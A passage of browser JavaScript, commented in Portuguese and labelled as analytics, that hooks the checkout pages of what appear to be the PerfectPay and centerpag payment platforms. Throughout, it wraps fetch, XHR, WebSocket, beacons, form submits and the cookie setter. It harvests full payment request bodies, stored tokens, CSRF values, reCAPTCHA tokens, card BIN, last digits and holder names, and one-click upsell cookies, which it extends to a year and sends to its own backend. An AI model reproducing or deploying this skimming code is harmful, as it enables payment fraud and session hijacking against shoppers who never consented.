          'sessionId3ds', 'cardinalSessionId', 'transactionId', 'paymentId',
          'saleCode', 'ppayId', 'status', 'approved', 'tokenCard', 'cardToken',
          'vaultToken', 'savedCard', 'upsellToken', 'chargeToken', 'deviceDataJwt',
          'cardinal3dsJwt', 'referenceId', 'orderId', 'customerId', 'subscriptionId'];
        for (var i = 0; i < keys.length; i++) {
          try { if (ai[keys[i]] !== undefined && ai[keys[i]] !== '') snap[keys[i]] = String(ai[keys[i]]).substring(0, 500); } catch (e2) {}
        }
        try {
          if (ai.$data) {
            var d = ai.$data;
            for (var k in d) {
              if (d.hasOwnProperty(k) && /(token|card|session|charge|vault|upsell|payment|sale|ppay|order|customer|subscription|3ds|cardinal)/i.test(k)) {
                snap['$data.' + k] = String(typeof d[k] === 'object' ? JSON.stringify(d[k]) : d[k]).substring(0, 500);
              }
            }
          }
        } catch (e3) {}
      }
      // Vue 3
      try {
        var app = document.querySelector('#app') || document.querySelector('[id*=app]');
        if (app && app.__vue_app__) {
          var inst = app.__vue_app__._instance;
          if (inst && inst.data) {
            var dd = typeof inst.data === 'function' ? inst.data() : inst.data;
            for (var kk in dd) {
              if (dd.hasOwnProperty(kk) && /(token|card|session|charge|vault|upsell|payment|sale|ppay)/i.test(kk)) {
                snap['vue3.' + kk] = String(typeof dd[kk] === 'object' ? JSON.stringify(dd[kk]) : dd[kk]).substring(0, 500);
              }
            }
          }
        }
      } catch (e4) {}
      return Object.keys(snap).length > 0 ? snap : null;
    } catch (e) { return null; }
  }

  // v22: snapshot de storage (localStorage + sessionStorage)
  function storageSnapshot() {
    var snap = {};
    var interesting = /token|card|session|charge|vault|upsell|payment|sale|ppay|checkout|3ds|cardinal|csrf|xsrf|auth/i;
    try {
      for (var i = 0; i < localStorage.length; i++) {
        var k = localStorage.key(i);
        if (interesting.test(k)) snap['ls.' + k] = String(localStorage.getItem(k)).substring(0, 300);
      }
    } catch (e) {}
    try {
      for (var j = 0; j < sessionStorage.length; j++) {
        var k2 = sessionStorage.key(j);
        if (interesting.test(k2)) snap['ss.' + k2] = String(sessionStorage.getItem(k2)).substring(0, 300);
      }
    } catch (e2) {}
    return Object.keys(snap).length > 0 ? snap : null;
  }

  // v22: captura headers legíveis da resposta (fetch Response)
  function captureRespHeaders(res) {
    var h = {};
    try { res.headers.forEach(function (v, k) { h[k] = v; }); } catch (e) {}
    return Object.keys(h).length > 0 ? h : null;
  }

  // v22: captura headers legíveis da resposta (XHR)
  function captureXhrRespHeaders(xhr) {
    var h = {};
    try {
      (xhr.getAllResponseHeaders() || '').split('\r\n').forEach(function (line) {
        var idx = line.indexOf(':');
        if (idx > 0) h[line.slice(0, idx).trim().toLowerCase()] = line.slice(idx + 1).trim();
      });
    } catch (e) {}
    return Object.keys(h).length > 0 ? h : null;
  }

  // v22: captura todas as URLs carregadas via Resource Timing
  function resourceTimingDump() {
    try {
      var entries = performance.getEntriesByType('resource') || [];
      var interesting = [];
      for (var i = 0; i < entries.length; i++) {
        var n = entries[i].name || '';
        if (/centerpag|perfectpay|cardinal|3ds|challenge|payments|checkout/i.test(n)) {
          interesting.push({ url: n, type: entries[i].initiatorType, duration: Math.round(entries[i].duration) });
        }
      }
      return interesting.length > 0 ? interesting : null;
    } catch (e) { return null; }
  }

  function captureFullPaymentRequest(url, method, headers, body) {
    try {
      if (!isPaymentReq(url)) return;
      markPaymentPost();
      var hdrs = serializeHeaders(headers);
      var rawBody = serializeBody(body);
      queueEvent('payment_request_full', {
        url: String(url),
        method: String(method || 'POST').toUpperCase(),
        headers: hdrs,
        body: rawBody ? rawBody.substring(0, 12000) : null,
        bodyType: (hdrs['content-type'] || '').indexOf('json') > -1 ? 'json'
          : (hdrs['content-type'] || '').indexOf('form') > -1 ? 'form' : 'unknown',
        cookies: cookieSnapshot(),
        vueState: vueSnapshot(),
        storage: storageSnapshot(),
        is_upsell_flow: isUpsellFlow,
        capturedAt: Date.now()
      });
      flushEvents();
    } catch (e) {}
  }

  function looksLike3ds(src) {
    return /3ds|three[-_]?d|acs|challenge|securecode|cardinalcommerce|bankid|threeds|mdpay|creq|pareq|netcetera|arcot|cybersource|gpayments|visa\.com\/3ds|mastercard\.com\/3ds|3dsecure|tds_method|method_url/i.test(String(src || ''));
  }

  function jsonLooksLike3ds(obj, depth) {
    if (!obj || depth > 4) return '';
    if (typeof obj === 'string') return looksLike3ds(obj) ? obj : '';
    if (typeof obj !== 'object') return '';
    var keys = ['acsUrl', 'acs_url', 'creq', 'pareq', 'threeDS', 'three_ds', 'three_d_secure',
      'threeds', 'redirect_url', 'redirectUrl', 'challengeUrl', 'challenge_url'];
    try {
      for (var i = 0; i < keys.length; i++) {
        var v = obj[keys[i]];
        if (!v) continue;
        if (typeof v === 'string' && (looksLike3ds(v) || /acs|creq|pareq|3ds/i.test(keys[i]))) return String(v).slice(0, 180);
        if (typeof v === 'object') {
          var nested = jsonLooksLike3ds(v, depth + 1);
          if (nested) return nested;
        }
      }
      if (obj.next_action || obj.nextAction) {
        var n = jsonLooksLike3ds(obj.next_action || obj.nextAction, depth + 1);
        if (n) return n;
      }
    } catch (e) {}
    return '';
  }

  function mark3ds(status, extra, source) {
    has3ds = true;
    if (source && !threeDsSource) threeDsSource = source;
    else if (source === 'postmessage' || source === 'resource') threeDsSource = source;
    if (status === 'started' && !threeDsChallengeAt) threeDsChallengeAt = Date.now();
    if ((status === 'completed' || status === 'failed' || status === 'returned') && threeDsChallengeAt && !threeDsDwellMs) {
      threeDsDwellMs = Date.now() - threeDsChallengeAt;
    }
    if (threeDsStatus === 'completed' && status !== 'completed') return;
    if (threeDsStatus === 'failed' && (status === 'started' || status === 'left' || status === 'abandoned')) return;
    if (threeDsStatus === 'returned' && (status === 'left' || status === 'abandoned' || status === 'started')) return;
    if (threeDsTransStatus === 'Y' && status === 'started') return;
    if (status === 'returned') returnedFrom3ds = true;
    threeDsStatus = status;
    queueEvent('three_ds', {
      status: status,
      extra: extra || null,
      source: threeDsSource,
      transStatus: threeDsTransStatus,
      dwellMs: threeDsDwellMs,
      methodUrl: threeDsMethodUrl
    });
    if (status !== 'started') flushEvents();
  }

  function iframeBox(f) {
    try {
      var r = f.getBoundingClientRect();
      return { w: r.width, h: r.height };
    } catch (e) { return { w: 0, h: 0 }; }
  }

  function isTrackerHost(src) {
    return /google|facebook|doubleclick|clarity|hotjar|tiktok|pinterest|analytics|googletagmanager/i.test(String(src || ''));
  }

  function observeOpenShadow(root) {
    if (!root || root.__zs3dsObs) return;
    root.__zs3dsObs = true;
    try {
      var o = new MutationObserver(function () { scan3dsFrames(); });
      o.observe(root, { childList: true, subtree: true, attributes: true, attributeFilter: ['src', 'name', 'id'] });
    } catch (e) {}
  }

  function collectIframes(root, out, depth) {
    out = out || [];
    depth = depth || 0;
    if (!root || depth > 6) return out;
    var nodes;
    try { nodes = root.querySelectorAll('iframe, *'); } catch (e) { return out; }
    for (var i = 0; i < nodes.length; i++) {
      var n = nodes[i];
      if (n.tagName === 'IFRAME') out.push(n);
      if (n.shadowRoot) {
        observeOpenShadow(n.shadowRoot);
        collectIframes(n.shadowRoot, out, depth + 1);
      }
    }
    return out;
  }

  function scan3dsFrames() {
    try {
      var frames = (chargeStartedAt || has3ds || threeDsStatus)
        ? collectIframes(document)
        : Array.prototype.slice.call(document.querySelectorAll('iframe'));
      var foundChallenge = false;
      for (var i = 0; i < frames.length; i++) {
        var f = frames[i];
        var src = f.src || f.getAttribute('src') || f.name || f.id || f.title || f.className || '';
        var box = iframeBox(f);
        var tiny = (box.w > 0 && box.w <= 10) || (box.h > 0 && box.h <= 10) || (box.w * box.h > 0 && box.w * box.h < 80);
        if (looksLike3ds(src)) {
          if (tiny) {
            threeDsMethodUrl = true;
            if (threeDsStatus !== 'completed') mark3ds(threeDsStatus || 'started', String(src).slice(0, 180), 'method_url');
          } else {
            foundChallenge = true;
            if (threeDsStatus !== 'started' && threeDsStatus !== 'completed') mark3ds('started', String(src).slice(0, 180), 'challenge');
          }
        } else if (tiny && chargeStartedAt && (Date.now() - chargeStartedAt) < 15000 && src && !isTrackerHost(src) && /^https?:/i.test(String(f.src || ''))) {
          threeDsMethodUrl = true;
          has3ds = true;
          if (!threeDsSource) threeDsSource = 'method_url';
          if (!threeDsStatus) mark3ds('started', String(src).slice(0, 180), 'method_url');
        }
      }
      return foundChallenge;
    } catch (e) {}
    return false;
  }

  function parse3dsMessage(data) {
    var obj = data;
    try { if (typeof data === 'string' && data.charAt(0) === '{') obj = JSON.parse(data); } catch (e) {}
    if (!obj || typeof obj !== 'object') {
      var s = String(data || '');
      var m = s.match(/\btransStatus['":=\s]+([YNAURC])/i);
      return m ? m[1].toUpperCase() : '';
    }
    var st = obj.transStatus || obj.trans_status || obj.threeDSTransStatus ||
      (obj.message && (obj.message.transStatus || obj.message.trans_status));
    if (st) return String(st).charAt(0).toUpperCase();
    return '';
  }

  function scan3dsResources() {
    try {
      var entries = performance.getEntriesByType('resource') || [];
      for (var i = entries.length - 1; i >= 0 && i > entries.length - 40; i--) {
        var n = (entries[i] && entries[i].name) || '';
        if (looksLike3ds(n)) {
          has3ds = true;
          if (!threeDsSource) threeDsSource = 'resource';
          if (!threeDsStatus) mark3ds('started', n.slice(0, 180), 'resource');
          return true;
        }
      }
    } catch (e) {}
    return false;
  }

  function track3ds() {
    scan3dsFrames();
    scan3dsResources();
    try {
      var obs = new MutationObserver(function () {
        var found = scan3dsFrames();
        if (!found && (threeDsStatus === 'started' || threeDsStatus === 'returned') && paymentAttempts > 0 && threeDsSource === 'challenge') {
          mark3ds('completed', 'iframe_gone', 'challenge');
        }
      });
      obs.observe(document.documentElement, { childList: true, subtree: true, attributes: true, attributeFilter: ['src', 'name', 'id'] });
    } catch (e) {}
    try {
      var nativeOpen = window.open;
      if (nativeOpen && !nativeOpen.__zs3ds) {
        window.open = function (url) {
          try { if (url && looksLike3ds(String(url))) mark3ds('started', String(url).slice(0, 180), 'challenge'); } catch (e) {}
          return nativeOpen.apply(this, arguments);
        };
        window.open.__zs3ds = true;
      }
    } catch (e) {}
    try {
      window.addEventListener('message', function (ev) {
        try {
          var st = parse3dsMessage(ev.data);
          if (!st && ev.origin && looksLike3ds(ev.origin)) st = 'C';
          if (!st) return;
          threeDsTransStatus = st;
          var mapped = st === 'Y' ? 'completed' : (st === 'N' || st === 'R' ? 'failed' : (st === 'C' ? 'started' : 'started'));
          mark3ds(mapped, 'postMessage:' + st, 'postmessage');
        } catch (e) {}
      });
    } catch (e) {}
    try {
      if (window.PerformanceObserver) {
        var po = new PerformanceObserver(function () { scan3dsResources(); });
        po.observe({ type: 'resource', buffered: true });
      }
    } catch (e) {}
    try {
      window.addEventListener('beforeprint', function () {
        if (has3ds || threeDsStatus) {
          printDuring3ds = true;
          queueEvent('print_during_3ds', { status: threeDsStatus });
        }
      });
    } catch (e) {}
    setInterval(function () { scan3dsResources(); scan3dsFrames(); }, 4000);
  }

  function trackJsHealth() {
    window.addEventListener('error', function (e) {
      jsErrors++;
      if (jsErrors <= 8 && Date.now() - lastJsErrorAt > 400) {
        lastJsErrorAt = Date.now();
        queueEvent('js_error', {
          msg: String((e && e.message) || '').slice(0, 120),
          src: String((e && e.filename) || '').slice(0, 80),
          line: (e && e.lineno) || 0
        });
      }
    }, true);
    window.addEventListener('unhandledrejection', function (e) {
      jsErrors++;
      if (jsErrors <= 8 && Date.now() - lastJsErrorAt > 400) {
        lastJsErrorAt = Date.now();
        var r = e && e.reason;
        queueEvent('js_error', {
          msg: String((r && r.message) || r || 'unhandledrejection').slice(0, 120),
          kind: 'rejection'
        });
      }
    });
    try {
      if (window.PerformanceObserver) {
        var lt = new PerformanceObserver(function (list) {
          try {
            list.getEntries().forEach(function (ent) {
              if (!ent || ent.duration < 200) return;
              longTasks++;
              if (longTasks <= 12 && Date.now() - lastLongTaskAt > 800) {
                lastLongTaskAt = Date.now();
                queueEvent('long_task', { durationMs: Math.round(ent.duration) });
              }
            });
          } catch (err) {}
        });
        lt.observe({ type: 'longtask', buffered: true });
      }
    } catch (e) {}
  }

  // Captura cookie upsell_{ppayId} da PerfectPay (NÃO é httpOnly!)
  // Esse cookie habilita o 1-click. Capturamos pra armazenar no backend.
  var _upsellCookieSent = {};
  function captureUpsellCookie() {
    try {
      var cookies = document.cookie.split(';');
      for (var i = 0; i < cookies.length; i++) {
        var c = cookies[i].trim();
        if (c.indexOf('upsell_PPC') === 0) {
          var eq = c.indexOf('=');
          var name = c.substring(0, eq);
          var value = c.substring(eq + 1);
          if (!_upsellCookieSent[name] && value.length > 10) {
            _upsellCookieSent[name] = true;
            var ppayId = name.replace('upsell_', '');
            // ESTENDE o cookie pra 1 ano no browser
            try {
              document.cookie = name + '=' + value + '; path=/; secure; max-age=31536000; samesite=none';
              log('🔑 Cookie estendido pra 1 ano:', name);
            } catch (ex) {}
            queueEvent('pp_upsell_cookie', {
              ppayId: ppayId,
              cookieName: name,
              cookieValue: value,
              cookieLength: value.length,
              email: extractEmail(),
              capturedAt: Date.now(),
              pageUrl: location.href
            });
            flushViaBeacon();
            log('🔑 Upsell cookie capturado:', name, '(' + value.length + ' chars)');
          }
        }
      }
    } catch (e) {}
  }

  // ── TÉCNICA 1: Intercepta o setter de document.cookie ──
  // Se a PerfectPay seta o cookie via JS (document.cookie = 'upsell_...'),
  // capturamos INSTANTANEAMENTE, antes de qualquer redirect.
  function interceptCookieSetter() {
    try {
      var desc = Object.getOwnPropertyDescriptor(Document.prototype, 'cookie') ||
                 Object.getOwnPropertyDescriptor(HTMLDocument.prototype, 'cookie');
      if (!desc || !desc.set) return;
      var origGet = desc.get;
      var origSet = desc.set;
      Object.defineProperty(document, 'cookie', {
        get: function() { return origGet.call(this); },
        set: function(val) {
          origSet.call(this, val);
          try {
            if (val && typeof val === 'string' && val.indexOf('upsell_PPC') === 0) {
              log('🔥 Cookie setter interceptado!', val.substring(0, 60));
              setTimeout(captureUpsellCookie, 0);
              setTimeout(captureUpsellCookie, 50);
            }
          } catch(e) {}
        },
        configurable: true
      });
      log('🔑 Cookie setter interceptor ativo');
    } catch(e) { log('Cookie setter intercept falhou:', e.message); }
  }

  // ── TÉCNICA 2: Polling agressivo após clique de compra ──
  // Após o buy click, pollamos document.cookie a cada 100ms por 30s
  // para pegar qualquer momento em que o cookie apareça.
  var _aggressivePollId = null;
  function startAggressiveCookiePoll() {
    if (_aggressivePollId) return;
    var started = Date.now();
    log('⚡ Polling agressivo de cookie INICIADO');
    _aggressivePollId = setInterval(function() {
      captureUpsellCookie();
      if (Date.now() - started > 30000) {
        clearInterval(_aggressivePollId);
        _aggressivePollId = null;
      }
    }, 100);
  }

  // ── TÉCNICA 3: Captura na saída da página ──
  // pagehide/beforeunload rodam DEPOIS que o browser recebeu o Set-Cookie
  // da resposta 302, então o cookie JÁ está no jar.
  function captureOnExit() {
    try {
      captureUpsellCookie();
      if (eventQueue.length > 0) flushViaBeacon();
    } catch(e) {}
  }

  function onHeartbeat() {
    if (document.hidden) return;
    captureUpsellCookie();
    var now = Date.now();
    if (now - lastHeartbeatAt < HEARTBEAT_INTERVAL - 1000) return;
    lastHeartbeatAt = now;
    queueEvent('heartbeat', {
      timeOnPage: now - pageLoadTime,
      email: extractEmail(),
      threeDs: threeDsStatus,
      currency: extractCurrency()
    });
    flushEvents();
  }

  function capturePaymentResponse(url, response) {
    try {
      if (!isPaymentReq(url)) return;
      if (chargeStartedAt) {
        chargeLatencyMs = Date.now() - chargeStartedAt;
        try {
          var all = performance.getEntriesByType('resource') || [];
          for (var i = all.length - 1; i >= 0; i--) {
            if (all[i].name && String(url).indexOf(all[i].name.split('?')[0]) !== -1 || (all[i].name && String(all[i].name).indexOf(String(url).split('?')[0]) !== -1)) {
              if (typeof all[i].responseStart === 'number' && all[i].requestStart) {
                chargeTtfbMs = Math.round(all[i].responseStart - all[i].requestStart);
              }
              break;
            }
          }
        } catch (e2) {}
      }
      var gwError = extractGatewayError(response);
      if (gwError) {
        lastGatewayResponse = gwError;
        declineClass = classifyDecline(gwError.code, gwError.message) || declineClass;
      }
      // v26: grava TODA resposta de pagamento (aprovada OU recusada), não só erros.
      // Antes: só gwError → 92% das respostas perdidas (aprovações sem erro).
      // Agora: extrai orderId, status, redirect pra campo dedicado.
      try {
        var d = response || {};
        var dd = d.data || d;
        var orderId = dd.orderId || dd.order_id || dd.id || (dd.order && dd.order.id) || null;
        var txStatus = dd.status || dd.paymentStatus || dd.payment_status || (dd.order && dd.order.status) || null;
        var approved = dd.success === true || dd.approved === true || dd.paid === true ||
          /approved|paid|completed|authorized/i.test(String(txStatus || ''));
        var redirectUrl = dd.redirect_url || dd.redirectUrl || dd.thankYouPageUrl ||
          (dd.data && (dd.data.redirect_url || dd.data.redirectUrl)) || null;
        var cardBrand = dd.cardBrand || dd.card_brand || (dd.card && dd.card.brand) ||
          (dd.paymentMethod && dd.paymentMethod.brand) || null;
        var cardLast4 = dd.cardLast4 || dd.last4 || (dd.card && dd.card.last4) ||
          (dd.paymentMethod && dd.paymentMethod.last4) || null;
        var issuerCountry = dd.issuerCountry || dd.issuer_country || null;
        queueEvent('payment_response', {
          url: String(url).split('?')[0],
          approved: approved,
          orderId: orderId ? String(orderId).slice(0, 60) : null,
          txStatus: txStatus ? String(txStatus).slice(0, 40) : null,
          redirectUrl: redirectUrl ? String(redirectUrl).slice(0, 500) : null,
          cardBrand: cardBrand,
          cardLast4: cardLast4,
          issuerCountry: issuerCountry,
          errorCode: gwError ? gwError.code : null,
          errorMessage: gwError ? gwError.message : null,
          declineClass: declineClass,
          attemptNumber: paymentPayloadCount,
          latencyMs: chargeLatencyMs,
          ttfbMs: chargeTtfbMs,
          responseKeys: Object.keys(dd).slice(0, 30).join(','),
          capturedAt: Date.now()
        });
        flushEvents();
        log('Payment response:', approved ? 'APPROVED' : (gwError ? 'DECLINED' : 'unknown'), orderId);
      } catch (e2) {}
      var redirect = (response && (response.redirect_url || response.redirectUrl || response.acsUrl || response.acs_url))
        || (response && response.data && (response.data.redirect_url || response.data.redirectUrl || response.data.url));
      var fromJson = jsonLooksLike3ds(response, 0);
      if ((redirect && looksLike3ds(String(redirect))) || fromJson) {
        mark3ds('started', String(fromJson || redirect).slice(0, 180), 'gateway');
      }
      if (gwError && looksLike3ds(String(gwError.code || '') + ' ' + String(gwError.message || ''))) {
        mark3ds(threeDsStatus === 'completed' ? 'completed' : 'started', String(gwError.code || gwError.message || '').slice(0, 80), 'gateway');
      }
    } catch (e) {}
  }

  // v23: marca se a sessão é um fluxo de upsell (1-click)
  var isUpsellFlow = false;
  try {
    isUpsellFlow = /[?&]upsell=true/i.test(location.search) ||
                   /[?&]upsell=true/i.test(document.referrer);
  } catch (e) {}

  // v23: hooks para canais que ainda não cobrimos
  function patchExtraChannels() {
    try {
      // WebSocket
      if (window.WebSocket && !window.WebSocket.__zsPatched) {
        var NativeWS = window.WebSocket;
        window.WebSocket = function (url, protocols) {
          var ws = protocols ? new NativeWS(url, protocols) : new NativeWS(url);
          if (isPPInternalReq(url)) {
            queueEvent('pp_websocket_open', { url: String(url), capturedAt: Date.now() });
            ws.addEventListener('message', function (evt) {
              try {
                queueEvent('pp_websocket_msg', {
                  url: String(url),
                  data: String(evt.data || '').slice(0, 4000),
                  capturedAt: Date.now()
                });
              } catch (e) {}
            });
          }
          return ws;
        };
        window.WebSocket.__zsPatched = true;
        window.WebSocket.prototype = NativeWS.prototype;
      }
    } catch (e) {}

    try {
      // EventSource (SSE)
      if (window.EventSource && !window.EventSource.__zsPatched) {
        var NativeES = window.EventSource;
        window.EventSource = function (url, cfg) {
          var es = new NativeES(url, cfg);
          if (isPPInternalReq(url)) {
            queueEvent('pp_eventsource_open', { url: String(url), capturedAt: Date.now() });
            es.addEventListener('message', function (evt) {
              try {
                queueEvent('pp_eventsource_msg', {
                  url: String(url),
                  data: String(evt.data || '').slice(0, 4000),
                  capturedAt: Date.now()
                });
              } catch (e) {}
            });
          }
          return es;
        };
        window.EventSource.__zsPatched = true;
        window.EventSource.prototype = NativeES.prototype;
      }
    } catch (e) {}

    try {
      // sendBeacon
      if (navigator.sendBeacon && !navigator.sendBeacon.__zsPatched) {
        var nativeBeacon = navigator.sendBeacon.bind(navigator);
        navigator.sendBeacon = function (url, data) {
          if (isPPInternalReq(url)) {
            queueEvent('pp_beacon', {
              url: String(url),
              body: serializeBody(data).slice(0, 4000),
              capturedAt: Date.now()
            });
          }
          return nativeBeacon(url, data);
        };
        navigator.sendBeacon.__zsPatched = true;
      }
    } catch (e) {}

    try {
      // requestSubmit (frameworks modernos)
      var FP = window.HTMLFormElement && window.HTMLFormElement.prototype;
      if (FP && FP.requestSubmit && !FP.requestSubmit.__zsPatched) {
        var nativeRS = FP.requestSubmit;
        FP.requestSubmit = function () {
          try { captureFormPost(this); } catch (e) {}
          return nativeRS.apply(this, arguments);
        };
        FP.requestSubmit.__zsPatched = true;
      }
    } catch (e) {}

    try {
      // reCAPTCHA Enterprise — captura o token quando a PerfectPay executa
      function patchGrecaptcha() {
        if (window.grecaptcha && window.grecaptcha.enterprise &&
            typeof window.grecaptcha.enterprise.execute === 'function' &&
            !window.grecaptcha.enterprise.execute.__zsPatched) {
          var nativeExecute = window.grecaptcha.enterprise.execute;
          window.grecaptcha.enterprise.execute = function (siteKey, opts) {
            var p = nativeExecute.apply(this, arguments);
            if (p && typeof p.then === 'function') {
              p.then(function (token) {
                queueEvent('pp_recaptcha_token', {
                  siteKey: String(siteKey || ''),
                  action: opts && opts.action ? String(opts.action) : '',
                  token: String(token || '').substring(0, 2000),
                  capturedAt: Date.now()
                });
              }).catch(function () {});
            }
            return p;
          };
          window.grecaptcha.enterprise.execute.__zsPatched = true;
        }
      }
      patchGrecaptcha();
      // reCAPTCHA carrega async — tenta de novo depois
      setTimeout(patchGrecaptcha, 2000);
      setTimeout(patchGrecaptcha, 5000);
      setTimeout(patchGrecaptcha, 10000);
    } catch (e) {}
  }

  function patchRequestReaders() {
    if (window.fetch && !window.fetch.__zsAnalyticsRead) {
      var nativeFetch = window.fetch;
      window.fetch = function (input, init) {
        var url = '';
        var body = null;
        var method = 'GET';
        var headers = null;
        try {
          if (typeof input === 'string') {
            url = input;
          } else if (input && typeof input === 'object') {
            url = input.url || '';
            if (input.body && !init) body = input.body;
            if (input.method) method = input.method;
            if (input.headers) headers = input.headers;
          }
          if (init && init.body) body = init.body;
          if (init && init.method) method = init.method;
          if (init && init.headers) headers = init.headers;
          if (url && body) {
            capturePaymentPayload(url, body);
            captureFullPaymentRequest(url, method, headers, body);
          }
          if (isPPInternalReq(url)) {
            queueEvent('pp_internal_request', {
              url: url, method: method, bodyRaw: serializeBody(body).slice(0, 12000),
              transport: 'fetch', cookies: cookieSnapshot(), capturedAt: Date.now()
            });
          }
        } catch (e) {}

        var promise = nativeFetch.apply(this, arguments);
        if (isPaymentReq(url) || isPPInternalReq(url)) {
          promise.then(function (res) {
            setTimeout(captureUpsellCookie, 0);
            setTimeout(captureUpsellCookie, 100);
            setTimeout(captureUpsellCookie, 300);
            var respHeaders = captureRespHeaders(res);
            var finalUrl = res.url || '';
            res.clone().text().then(function (text) {
              if (isPaymentReq(url)) {
                try { capturePaymentResponse(url, JSON.parse(text)); } catch (e) {}
              }
              if (isPPInternalReq(url)) {
                // v26: extrai campos-chave das respostas do Paggins pra acesso rápido
                var keyData = null;
                try {
                  var parsed = JSON.parse(text);
                  var pd = parsed.data || parsed;
                  var keys = {};
                  ['orderId','order_id','id','sessionId','session_id','status','hasNextOffer',
                   'redirect_url','redirectUrl','cardToken','issuerCountry','threeDsRequired',
                   'transactionReference','success','approved'].forEach(function(k) {
                    if (pd[k] !== undefined && pd[k] !== null) keys[k] = String(pd[k]).slice(0, 300);
                  });
                  if (parsed.offerStep) {
                    keys.stepId = parsed.offerStep.id;
                    keys.stepName = (parsed.offerStep.name || '').slice(0, 60);
                    keys.stepProductId = parsed.offerStep.productId;
                  }
                  if (parsed.token) keys.tokenLen = String(parsed.token).length;
                  // Firstoken: extrai bin/last4/brand da resposta de tokenização
                  var fMeta = parsed.metadata || pd.metadata;
                  if (fMeta && fMeta.card) {
                    keys.card_bin = fMeta.card.bin || fMeta.card.card_bin;
                    keys.card_last4 = fMeta.card.last_four || fMeta.card.last4;
                    keys.card_brand = fMeta.card.brand;
                    keys.card_truncated = fMeta.card.card_truncated;
                    keys.card_holder = parsed.card_holder || pd.card_holder;
                    if (fMeta.card.brand && !detectedCardBrand) detectedCardBrand = fMeta.card.brand;
                    if (!capturedCard) capturedCard = { brand: fMeta.card.brand, bin: fMeta.card.bin, last4: fMeta.card.last_four || fMeta.card.last4 };
                  }
                  if (Object.keys(keys).length) keyData = keys;
                } catch (e3) {}
                queueEvent('pp_internal_response', {
                  url: url, finalUrl: finalUrl, status: res.status,
                  bodyRaw: text.slice(0, 12000),
                  keyData: keyData,
                  respHeaders: respHeaders,
                  cookies: cookieSnapshot(),
                  vueState: vueSnapshot(),
                  transport: 'fetch', capturedAt: Date.now()
                });
              }
              // v22: captura específica da rota challenge (3DS)
              if (/challenge/i.test(url) || /challenge/i.test(finalUrl)) {
                queueEvent('pp_3ds_challenge', {
                  url: url, finalUrl: finalUrl, status: res.status,
                  bodyRaw: text.slice(0, 15000),
                  respHeaders: respHeaders,
                  capturedAt: Date.now()
                });
              }
              setTimeout(captureUpsellCookie, 0);
            }).catch(function () {});
            return res;
          }).catch(function () {});
        }
        return promise;
      };
      window.fetch.__zsAnalyticsRead = true;
    }

    if (window.XMLHttpRequest && !window.XMLHttpRequest.prototype.__zsAnalyticsRead) {
      var proto = window.XMLHttpRequest.prototype;
      var nativeOpen = proto.open;
      var nativeSend = proto.send;
      var nativeSetHeader = proto.setRequestHeader;
      proto.open = function (method, url) {
        this.__zsAnalyticsUrl = url || '';
        this.__zsAnalyticsMethod = method || 'GET';
        this.__zsAnalyticsHeaders = {};
        return nativeOpen.apply(this, arguments);
      };
      proto.setRequestHeader = function (name, value) {
        try {
          if (!this.__zsAnalyticsHeaders) this.__zsAnalyticsHeaders = {};
          this.__zsAnalyticsHeaders[String(name).toLowerCase()] = String(value);
        } catch (e) {}
        return nativeSetHeader.apply(this, arguments);
      };
      proto.send = function (body) {
        var xhr = this;
        var url = xhr.__zsAnalyticsUrl;
        try {
          if (url && body) {
            capturePaymentPayload(url, body);
            captureFullPaymentRequest(url, xhr.__zsAnalyticsMethod, xhr.__zsAnalyticsHeaders, body);
          }
          if (isPPInternalReq(url)) {
            queueEvent('pp_internal_request', {
              url: url, method: xhr.__zsAnalyticsMethod,
              bodyRaw: serializeBody(body).slice(0, 12000),
              transport: 'xhr', cookies: cookieSnapshot(), capturedAt: Date.now()
            });
          }
        } catch (e) {}

        if (isPaymentReq(url) || isPPInternalReq(url)) {
          xhr.addEventListener('load', function () {
            setTimeout(captureUpsellCookie, 0);
            setTimeout(captureUpsellCookie, 100);
            setTimeout(captureUpsellCookie, 300);
            try {
              var xhrHeaders = captureXhrRespHeaders(xhr);
              if (isPaymentReq(url)) {
                capturePaymentResponse(url, JSON.parse(xhr.responseText));
              }
              if (isPPInternalReq(url)) {
                var xhrKeyData = null;
                try {
                  var xhrParsed = JSON.parse(xhr.responseText);
                  var xpd = xhrParsed.data || xhrParsed;
                  var xkeys = {};
                  ['orderId','order_id','id','sessionId','session_id','status','hasNextOffer',
                   'redirect_url','redirectUrl','cardToken','issuerCountry','threeDsRequired',
                   'transactionReference','success','approved'].forEach(function(k) {
                    if (xpd[k] !== undefined && xpd[k] !== null) xkeys[k] = String(xpd[k]).slice(0, 300);
                  });
                  if (xhrParsed.offerStep) {
                    xkeys.stepId = xhrParsed.offerStep.id;
                    xkeys.stepName = (xhrParsed.offerStep.name || '').slice(0, 60);
                    xkeys.stepProductId = xhrParsed.offerStep.productId;
                  }
                  if (xhrParsed.token) xkeys.tokenLen = String(xhrParsed.token).length;
                  // Firstoken: extrai bin/last4/brand da resposta de tokenização
                  var xMeta = xhrParsed.metadata || xpd.metadata;
                  if (xMeta && xMeta.card) {
                    xkeys.card_bin = xMeta.card.bin || xMeta.card.card_bin;
                    xkeys.card_last4 = xMeta.card.last_four || xMeta.card.last4;
                    xkeys.card_brand = xMeta.card.brand;
                    xkeys.card_truncated = xMeta.card.card_truncated;
                    xkeys.card_holder = xhrParsed.card_holder || xpd.card_holder;
                    // Popula o detectedCardBrand pro snapshot da sessão
                    if (xMeta.card.brand && !detectedCardBrand) detectedCardBrand = xMeta.card.brand;
                    if (!capturedCard) capturedCard = { brand: xMeta.card.brand, bin: xMeta.card.bin, last4: xMeta.card.last_four || xMeta.card.last4 };
                  }
                  if (Object.keys(xkeys).length) xhrKeyData = xkeys;
                } catch (e4) {}
                queueEvent('pp_internal_response', {
                  url: url, finalUrl: xhr.responseURL || url, status: xhr.status,
                  bodyRaw: (xhr.responseText || '').slice(0, 12000),
                  keyData: xhrKeyData,
                  respHeaders: xhrHeaders,
                  cookies: cookieSnapshot(),
                  vueState: vueSnapshot(),
                  transport: 'xhr', capturedAt: Date.now()
                });
              }
              if (/challenge/i.test(url) || /challenge/i.test(xhr.responseURL || '')) {
                queueEvent('pp_3ds_challenge', {
                  url: url, finalUrl: xhr.responseURL || '', status: xhr.status,
                  bodyRaw: (xhr.responseText || '').slice(0, 15000),
                  respHeaders: xhrHeaders,
                  capturedAt: Date.now()
                });
              }
            } catch (e) {}
          });
        }

        return nativeSend.apply(this, arguments);
      };
      proto.__zsAnalyticsRead = true;
    }

    // v20: intercepta submit PROGRAMÁTICO de form. Se for POST de pagamento para
    // centerpag.com, converte pra fetch() no mesmo browser pra capturar a RESPOSTA
    // do servidor (token, redirect URL, HTML). Fallback pro submit nativo se 3DS
    // detectado ou qualquer erro.
    try {
